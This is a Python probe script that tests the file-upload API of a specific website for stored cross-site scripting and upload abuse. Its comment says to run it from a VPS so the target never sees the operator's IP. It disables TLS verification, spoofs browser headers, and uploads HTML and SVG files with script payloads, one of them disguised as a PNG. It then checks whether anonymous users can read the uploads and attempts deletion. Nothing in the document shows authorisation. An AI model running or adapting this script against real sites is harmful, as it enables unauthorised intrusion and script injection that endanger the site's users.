#!/usr/bin/env python3
# Phase6 rcs_uploads probe (run ON VPS so target never sees local IP)
import base64, hashlib, http.client, json, ssl, time, datetime

BASE = "txzxkf.com"
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
V1 = "wvnj5nfobf3u6j2"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def req(method, path, visitor=None, body=None, ctype=None, extra=None, timeout=25):
    h = {"Accept": "application/json", "User-Agent": UA, "Origin": "https://txzxkf.com",
         "Referer": "https://txzxkf.com/chat/"}
    if visitor is not None:
        h.update({"x-rcs-visitor": visitor, "x-rcs-client": "web", "x-rcs-gate": "", "x-rcs-epoch": "50"})
    if extra:
        h.update(extra)
    if ctype:
        h["Content-Type"] = ctype
    c = http.client.HTTPSConnection(BASE, 443, timeout=timeout, context=CTX)
    c.request(method, path, body=body, headers=h)
    r = c.getresponse(); raw = r.read(); hs = {k: v for k, v in r.getheaders()}; st = r.status
    c.close()
    return st, raw, hs

def mp(field, filename, ctype, data):
    b = "----p6boundary9k2x"
    body = (("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\nContent-Type: %s\r\n\r\n" % (b, field, filename, ctype)).encode()
            + data + ("\r\n--%s--\r\n" % b).encode())
    return body, "multipart/form-data; boundary=" + b

def jparse(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None

out = {"ts": datetime.datetime.now(datetime.timezone.utc).isoformat(), "visitor": V1, "tests": []}

# 0) epoch
st, raw, hs = req("GET", "/api/rcs/data/epoch")
out["epoch"] = {"status": st, "body": raw.decode("utf-8", "replace")[:200]}
time.sleep(0.5)

PNG = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==")
HTML = b'<!doctype html><html><body><script>alert(document.domain)</script>p6-upload-probe</body></html>'
SVG = b'<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>alert(document.domain)</script><rect width="10" height="10" fill="red"/></svg>'
TS = datetime.datetime.now(datetime.timezone.utc).strftime("%H%M%S")

uploads = []
cases = [
    ("anon_png", None, "p6_%s.png" % TS, "image/png", PNG),
    ("visitor_png", V1, "p6_%s.png" % TS, "image/png", PNG),
    ("visitor_html", V1, "p6_%s.html" % TS, "text/html", HTML),
    ("visitor_html_as_png", V1, "p6_%s.html.png" % TS, "image/png", HTML),
    ("visitor_svg", V1, "p6_%s.svg" % TS, "image/svg+xml", SVG),
]

for name, visitor, fn, ct, data in cases:
    body, bct = mp("file", fn, ct, data)
    st, raw, hs = req("POST", "/api/collections/rcs_uploads/records", visitor=visitor, body=body, ctype=bct, timeout=40)
    j = jparse(raw)
    rec = {"name": name, "status": st, "resp_headers": {k.lower(): v for k, v in hs.items() if k.lower() in ("content-type", "content-length", "x-content-type-options")},
           "body": (j if j is not None else raw.decode("utf-8", "replace")[:500])}
    if isinstance(j, dict) and j.get("id"):
        rec["id"] = j.get("id"); rec["file"] = j.get("file")
        uploads.append(rec)
    out["tests"].append(rec)
    time.sleep(0.7)

# For each created upload, check anonymous read and record read; try cleanup delete as visitor
for rec in uploads:
    uid = rec["id"]; fn = rec.get("file") or ""
    url = "/api/files/rcs_uploads/%s/%s" % (uid, fn)
    st, raw, hs = req("GET", url)
    rec["anon_get_file"] = {
        "url": url, "status": st, "len": len(raw),
        "headers": {k.lower(): v for k, v in hs.items() if k.lower() in ("content-type", "content-length", "x-content-type-options", "content-disposition", "cache-control", "content-security-policy", "server")},
        "sha256_16": hashlib.sha256(raw).hexdigest()[:16],
        "body_head": raw[:120].decode("utf-8", "replace")
    }
    time.sleep(0.5)
    st, raw, hs = req("GET", url, visitor=V1)
    rec["visitor_get_file"] = {"status": st, "len": len(raw), "content_type": hs.get("Content-Type")}
    time.sleep(0.5)
    st, raw, hs = req("GET", "/api/collections/rcs_uploads/records/%s" % uid, visitor=V1)
    rec["visitor_get_record"] = {"status": st, "body": raw.decode("utf-8", "replace")[:400]}
    time.sleep(0.5)
    st, raw, hs = req("GET", "/api/collections/rcs_uploads/records/%s" % uid)
    rec["anon_get_record"] = {"status": st, "body": raw.decode("utf-8", "replace")[:200]}
    time.sleep(0.5)
    st, raw, hs = req("DELETE", "/api/collections/rcs_uploads/records/%s" % uid, visitor=V1)
    rec["visitor_delete"] = {"status": st, "body": raw.decode("utf-8", "replace")[:200]}
    time.sleep(0.5)

print(json.dumps(out, ensure_ascii=False, indent=1))
